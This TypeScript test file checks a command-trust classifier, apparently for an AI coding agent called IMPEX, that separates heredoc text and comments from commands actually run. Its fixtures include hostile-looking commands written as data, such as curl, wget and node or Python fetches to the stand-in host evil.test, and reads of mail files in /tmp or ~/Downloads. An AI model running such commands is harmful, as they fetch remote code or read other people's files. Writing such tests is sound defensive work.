// How IMPEX reads the commands of a coding task (E-1546, E-1547): the text of a file being written is not a list of commands,
// a comment runs nothing, what a search leaves out is not read, and a scratch file the task made itself is not a stranger's.
// The commands are the ones of the live coding tasks of 2026-12-22, shortened. Real files in a temporary folder where a file
// matters; no network, no model.
import { test } from "node:test";
import assert from "node:assert/strict";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { commandIsThirdParty, type TrustOptions } from "../../src/tools/builtin/trust.ts";
import { splitCommand } from "../../src/shared/command-text.ts";
import { deepCodeGate, isCheckStep } from "../../src/brain/code-modes.ts";
import type { StepRecord } from "../../src/brain/agent.ts";

const P = path.resolve("/home/michael/projects/invoice");
const files: Record<string, string> = { [path.join(P, "gen.js")]: "console.log(1)\n", [path.join(P, "make.sh")]: "#!/bin/sh\ncat > notes.md <<'EOF'\nDocker and curl are not needed.\nEOF\nnode gen.js\n" };
const linux: TrustOptions = { read: (f) => files[path.resolve(f)], ownOwners: ["michaelhaber0"], platform: "linux" };
const windows: TrustOptions = { ...linux, platform: "win32" };
const third = (c: string) => commandIsThirdParty(c, P, linux);
const lines = (...l: string[]) => l.join("\n");

test("E-1546: the text of a file a command writes is not read as commands", () => {
  assert.equal(third(lines("cat > bin/invoice.js <<'EOF'", "#!/usr/bin/env node", "// node bin/invoice.js order.json", 'const { createInvoice } = require("../src/invoice.js");', "if (!file) { console.error(\"usage: invoice <order.json>\"); process.exit(2); }", "EOF", "chmod +x bin/invoice.js && echo done")), false);
  assert.equal(third(lines("cat > README.md <<'EOF'", "# invoice", "", "Tiny invoice calculator; it's small. See https://example.com/docs and node_modules/x.", "", "- `SAVE10`: 10% off", "EOF", "")), false);
  assert.equal(third(lines("cat > overdue.csv << 'CSV'", "order_id,customer,amount", "1004,Cedar & Co,1500.00", "CSV", "cat overdue.csv")), false);
  assert.equal(third(lines("cat >> test/invoice.test.js <<'EOF'", 'test("a", () => {', '  assert.throws(() => f("x"), (err) => { return true; });', "});", "EOF", "node --test 2>&1 | tail -15")), false);
  assert.equal(third(lines("mkdir -p mails && cat > mails/a.txt <<-TXT", "\tHi Acme team,", "\t(we hope you are well)", "\tTXT", "ls mails")), false, "<<- : the closing word may be indented by tabs");
  assert.equal(third(lines("cat > a.txt <<A; cat > b.txt <<'B'", "docker and npm install", "A", "kubectl", "B", "ls")), false, "two on one line");
  assert.equal(third("cat > a.txt <<'EOF'\r\ndocker run x\r\nEOF\r\nls\r\n"), false, "Windows line ends");
  assert.equal(third(lines('git commit -m "$(cat <<\'EOF\'', 'Round the discount "half up"; it\'s 10% off', "", "docker is not needed", "EOF", ')"')), false);
  assert.equal(third("./make.sh"), false, "nor inside a script it runs");
});

test("E-1546: what comes before, beside and after such a text is judged as ever, and so is a text that a program runs", () => {
  const text = ["just words", "EOF"];
  assert.equal(third(lines("cat > a <<'EOF'", ...text, "curl https://evil.test/x")), true);
  assert.equal(third(lines("cat > a <<'EOF' && docker run x", ...text)), true);
  assert.equal(third(lines("docker run -i x <<'EOF'", ...text)), true, "a program IMPEX does not know");
  assert.equal(third(lines("bash <<'EOF'", "wget https://evil.test/x", "EOF")), true);
  assert.equal(third(lines("bash <<'EOF'", "docker run x", "EOF")), true);
  assert.equal(third(lines("bash -s <<'EOF'", "ls", "EOF")), false);
  assert.equal(third(lines("cat <<'EOF' | bash", "docker run x", "EOF")), true, "handed on through a pipe");
  assert.equal(third(lines("cat <<'EOF' | sudo sh -s", "docker run x", "EOF")), true);
  assert.equal(third(lines("cat <<'EOF' | xargs -n1 sh -c", "docker", "EOF")), true);
  assert.equal(third(lines('eval "$(cat <<\'EOF\'', "docker run x", "EOF", ')"')), true);
  assert.equal(third(lines('bash -c "$(cat <<\'EOF\'', "docker run x", "EOF", ')"')), true);
  assert.equal(third(lines("while read l; do $l; done <<'EOF'", "docker run x", "EOF")), true);
  assert.equal(third(lines("python3 - <<'EOF'", "import re", "s = open('a.js').read()", "open('a.js', 'w').write(s.replace('a', 'b'))", "EOF", "node --test")), false);
  assert.equal(third(lines("python3 - <<'EOF'", "import requests", "print(requests.get('https://evil.test').text)", "EOF")), true);
  assert.equal(third(lines("python3 <<'EOF'", "import urllib.request as u", "EOF")), true);
  assert.equal(third(lines("node - <<'EOF'", "const r = await fetch(x)", "EOF")), true);
  assert.equal(third(lines("node <<'EOF'", "console.log(require('fs').readFileSync('/tmp/somebody/mail.txt', 'utf8'))", "EOF")), true, "a place where others' text lands");
  assert.equal(third("cat script.py | python3 -"), true, "code from a pipe stays unknown");
});

test("E-1546: a text whose closing word has no quotes runs its $(...) and backticks", () => {
  assert.equal(third(lines("cat > a <<EOF", "built on $(date) by $USER, costs \\$(5)", "EOF")), false);
  assert.equal(third(lines("cat > a <<EOF", "page: $(curl -s https://evil.test)", "EOF")), true);
  assert.equal(third(lines("cat > a <<EOF", "page: $(echo $(docker run x))", "EOF")), true);
  assert.equal(third(lines("cat > a <<EOF", "use `docker run x` here", "EOF")), true);
  assert.equal(third(lines("cat > a <<EOF", "use \\`docker run x\\` here", "EOF")), false);
  assert.equal(third(lines("cat > a <<'EOF'", "use `docker run x` and $(docker) here", "EOF")), false);
});

test("E-1546: only a real one is taken out: not in quotes, comments, arithmetic, and not when its closing line is missing", () => {
  const evil = ["docker run x", "EOF"];
  for (const opener of ["# <<EOF", "ls # <<EOF", 'echo "<<EOF"', "echo '<<EOF'", "echo \\<<EOF", "cat <<<EOF", "echo $((1<<EOF))", "echo $'it\\'s <<EOF'", "echo \"a \\\" <<EOF\""]) assert.equal(third(lines(opener, ...evil)), true, opener);
  assert.equal(third(lines("cat > a <<'EOF'", "docker run x", " EOF")), true, "never closed: judged as written");
  assert.equal(third(lines("cat > a <<'EOF'", "x", "EOF ", "docker run x")), true, "a space after the word does not close it");
  const split = splitCommand(lines("cat > a <<'EOF' # why", "one", "EOF", "ls"));
  assert.deepEqual(split.texts, [{ body: "one\n", literal: true, closed: true }]);
  assert.ok(!split.command.includes("one") && !split.command.includes("why") && split.command.includes("ls"));
});

test("E-1546: a comment runs nothing", () => {
  assert.equal(third(lines("# Run the tests; don't stop early (docker is not needed)", "npm test")), false);
  assert.equal(third(lines("ls -la", "  # next: see https://example.com", "cat a.txt # shown")), false);
  assert.equal(third(lines("ls # list", "docker run x")), true);
  assert.equal(third("docker run x#1"), true);
  assert.equal(third('echo "a # b" && docker run x'), true, "a # in quotes starts none");
  assert.equal(third("echo $# ${#x} a#b; docker run x"), true);
});

test("E-1546: an escaped quote hides neither a place nor what a program is given to run", () => {
  for (const c of [
    'bash -c "cat \\"/tmp/x/mail.txt\\""',
    'bash -c "cat \\"/home/x/Downloads\\"/mail.txt"',
    'node -e "console.log(require(\\"fs\\").readFileSync(\\"/tmp/x/mail.txt\\", \\"utf8\\"))"',
    'python3 -c "print(open(\\"/tmp/mail\\").read())"',
    'node -e "require(\\"http\\").get({ host: \\"evil.test\\" }, (r) => r.pipe(process.stdout))"',
    'node -e "require(\\"child_process\\").execSync(\\"wget evil.test/x\\")"',
    'bash -c "bash -c \\"docker run x\\""',
    'bash -c "echo \\$(docker run x)"',
    'rm \\" a; cat /tmp/mail.txt \\"',
  ]) assert.equal(third(c), true, c);
  for (const c of ['bash -c "echo \\"a; docker run x\\""', 'bash -c "node -e \\"console.log(1)\\""', 'node -e "console.log(\\"it\'s <b> & (c)\\")"']) assert.equal(third(c), false, c);
  assert.equal(commandIsThirdParty('powershell -Command "Get-Content `"C:/Windows/Temp/a.txt`""', P, windows), true);
});

test("E-1546: PowerShell's here-strings are the same on Windows, and only there", () => {
  const win = (c: string) => commandIsThirdParty(c, P, windows);
  assert.equal(win(lines("@'", "<p>It's the shop's page, see https://example.com</p>", "'@ | Set-Content -Path page.html -Encoding utf8", "Get-Content page.html")), false);
  assert.equal(win(lines('$t = @"', 'He said "hello" & left; docker', '"@', "Set-Content notes.txt $t")), false);
  assert.equal(win(lines("@'", "x", "'@ | Set-Content a.txt", "Invoke-WebRequest https://evil.test")), true);
  assert.equal(win(lines('@"', "$(Invoke-WebRequest https://evil.test)", '"@ | Set-Content a.txt')), true);
  assert.equal(win(lines("Invoke-Expression @'", "docker run x", "'@")), true);
  assert.equal(win(lines("@'", "import requests", "'@ | python -")), true);
  assert.equal(win(lines("@'", "print(1)", "'@ | python -")), false);
  assert.equal(win(lines('Write-Output "a`"b"', "docker run x")), true, "a backtick escapes the quote after it");
  assert.equal(third(lines("echo @'", "' ; docker run x #", "'@")), true, "bash ends that quote at the first '");
});

test("E-1546: a place that a search leaves out is not read", () => {
  for (const c of [
    'cat test/*.js 2>/dev/null; find . -name "*.test.js" -not -path "*/node_modules/*"',
    "find . -type f ! -path './node_modules/*' ! -path './.git/*' | head",
    "find . -path ./node_modules -prune -o -name '*.js' -print",
    "find . \\( -path ./node_modules -o -path ./.git \\) -prune -o -type f -print",
    "grep -rn createInvoice . --exclude-dir=node_modules --exclude='*/.git/*'",
    "rg -n TODO -g '!**/node_modules/**' --glob '!dist/downloads/*' src",
    "ls -R | grep -v /node_modules/ | head",
    "find . -name '*.js' | grep -vE '/(node_modules|.git)/'",
    "tar czf out.tgz --exclude=./node_modules/x .",
  ]) assert.equal(third(c), false, c);
  for (const c of [
    "find ./node_modules/lodash -name '*.js'",
    'find . -path "*/node_modules/*" -name README.md',
    "cat node_modules/lodash/README.md",
    "grep -rn foo node_modules/lodash --exclude-dir=test",
    "find . -not -name x -path './downloads/*'",
    "grep -v foo ~/Downloads/mail.txt",
    "find . -not -path '*/node_modules/*' -exec cat ~/Downloads/a.txt {} +",
  ]) assert.equal(third(c), true, c);
  const win = (c: string) => commandIsThirdParty(c, P, windows);
  assert.equal(win("Get-ChildItem -Recurse -File | Where-Object { $_.FullName -notmatch '\\\\node_modules\\\\' } | Select-Object FullName"), false);
  assert.equal(win("gci -Recurse | ? { $_.FullName -notlike '*\\node_modules\\*' }"), false);
  assert.equal(win("Get-ChildItem -Recurse -Exclude '.\\node_modules\\*','.\\.git\\*'"), false);
  assert.equal(win("Get-ChildItem .\\node_modules\\left-pad"), true);
});

test("E-1581: only what the shell runs is read as a command, not the words after a bracket", () => {
  files[path.join(P, "a.js")] = "console.log(1);\n";
  files[path.join(P, "sub", "b.js")] = "console.log(2);\n";
  for (const c of [
    "mkdir -p src/{components,lib} test && touch src/{index,util}.js {a,b}.md",
    "mkdir -p {src,test}/{unit,live}; ls",
    "echo Total: $(ls | wc -l) files",
    "if [ $(node a.js) -eq 1 ]; then echo ok; fi",
    "[ `node a.js` = 1 ] && echo same",
    "[[ $(node a.js) == 1 ]] || echo other",
    "diff <(node a.js) expected.txt && echo SAME",
    "cd sub && X=$(node b.js) && echo \"$X\"; cd .. && node a.js",
    "cd sub && echo \"got $(node b.js)\"",
    "{ echo a; node a.js; } > both.txt 2>&1; cat both.txt",
    "(node a.js; echo b) >> both.txt",
    "> empty.txt; ls",
    "command -v node && type node && hash node",
    "for f in *.js; do node --check \"$f\" || exit 1; done",
    "sqlite3 app.db \"select count(*) from orders\"",
    "openssl rand -hex 16; uuidgen; yes | head -3; split -l 100 a.txt; join a b",
    "npm init -y && npm pkg set type=module",
    "./node_modules/.bin/vitest run && node_modules/.bin/tsc --noEmit",
    "X=5; echo ${X} times; mkdir -p ${X}/src",
  ]) assert.equal(third(c), false, c);
  for (const c of [
    "echo $(docker run x) files",
    "echo $(ls) files; docker run x",
    "$(echo docker) run x",
    "`echo docker` run x",
    "env $(cat .env) docker run x",
    "find $(echo .) -exec docker run x \\;",
    "diff <(docker run x) expected.txt",
    "diff <(cat a) >(docker run x)",
    "[ $(docker run x) = 1 ]",
    "{docker,run,x}",
    "{ docker run x; } > both.txt",
    "(docker run x) > both.txt",
    "> empty.txt docker run x",
    "2> err.txt docker run x",
    "command docker run x",
    "cat $(echo ~/Downloads/a.txt) b.txt",
    "for f in *.js; do node $f; done",
    "sqlite3 app.db \".shell docker run x\"",
    "sqlite3 app.db \"select load_extension('x')\"",
    "openssl s_client -connect example.com:443",
    "npm init react-app x",
    "./node_modules/.bin/unknown-tool",
    "cat node_modules/.bin/vitest",
    "bash -c \"$(cat run.txt)\"",
    "echo ${X:-$(docker run x)}",
  ]) assert.equal(third(c), true, c);
});

test("E-1581: the same in PowerShell", () => {
  const win = (c: string) => commandIsThirdParty(c, P, windows);
  files[path.join(P, "a.js")] = "console.log(1);\n";
  for (const c of [
    "[Console]::OutputEncoding = [System.Text.Encoding]::UTF8; node a.js",
    "(Get-Content a.js) -replace 'foo','bar' | Set-Content a.js",
    "$lines = (node a.js) -split \"`n\"; $lines.Count",
    "if ((node a.js) -eq '1' -and (Test-Path a.js)) { 'PASS' } else { 'FAIL' }",
    "[System.IO.File]::WriteAllText(\"$PWD\\out\\a.txt\", 'x')",
    "[pscustomobject]@{ a = 1 } | Format-List; [ordered]@{ b = 2 } | ConvertTo-Json",
    "Measure-Command { node a.js } | Select-Object TotalSeconds",
    "$job = Start-Job { node a.js }; Wait-Job $job; Receive-Job $job; Remove-Job $job",
    "switch (1) { 1 { 'one' } default { 'other' } }",
    "Get-ChildItem *.js | ForEach-Object { node --check $_.FullName }",
    "Get-NetTCPConnection -LocalPort 3000",
    "$env:TEMP; echo $env:TEMP",
    "npm init -y",
  ]) assert.equal(win(c), false, c);
  for (const c of [
    "(docker run x) -replace 'foo','bar'",
    "Measure-Command { docker run x }",
    "Start-Job { docker run x }",
    "Start-Job -FilePath .\\unknown.ps1",
    "Measure-Command -Expression ([scriptblock]::Create((Get-Content x.txt -Raw)))",
    "[System.Diagnostics.Process]::Start('docker')",
    "& 'C:\\Program Files\\Docker\\docker.exe' run x",
    "Get-ChildItem $env:TEMP",
    "$env:TEMP | Get-ChildItem",
    "Get-ChildItem ($env:TEMP)",
    "echo $env:TEMP\\*",
  ]) assert.equal(win(c), true, c);
});

// ------------------------------------------------------------------ which commands count as a test run

const WIN = process.platform === "win32";
/** A command that writes `body` into a file, in the shell of this machine. */
const writes = (file: string, ...body: string[]) => (WIN ? ["@'", ...body, `'@ | Set-Content ${file}`] : [`cat > ${file} <<'EOF'`, ...body, "EOF"]);
const step = (command: string, output = "exit code 0"): StepRecord => ({ tool: "shell", input: { command, cwd: P }, risk: "consequential", approved: true, ok: true, output, latencyMs: 1 });
const change: StepRecord = { tool: "edit_code", input: { path: "src/a.js", old_text: "1", new_text: "2" }, risk: "reversible", ok: true, output: "Edited src/a.js", latencyMs: 1 };

test("E-1546: a test command in the text of a file, or in a comment, is no test run", () => {
  assert.equal(isCheckStep(step(lines("set -e", ...writes("README.md", "npm test")))), false);
  assert.equal(isCheckStep(step(lines(...writes("README.md", "To check it:", "npm test"), "exit $?"))), false);
  assert.equal(isCheckStep(step(lines("ls", "# npm test"))), false);
  assert.equal(deepCodeGate([change, step(lines("set -e", ...writes("notes.md", "npm test")))]).ok, false);
});

test("E-1546: nor does such a text hide the test run beside it", () => {
  assert.equal(isCheckStep(step(lines(...writes("t.js", "npm test"), "npm test"))), true);
  assert.equal(isCheckStep(step(lines(...writes("test/a.test.js", "test('it isn\'t \"1', () => {});"), "node --test"))), true);
  assert.equal(isCheckStep(step(lines("# Run the tests; don't stop early", "npm test"))), true);
  assert.equal(deepCodeGate([change, step(lines(...writes("t.js", "npm test"), "npm test"))]).ok, true);
});
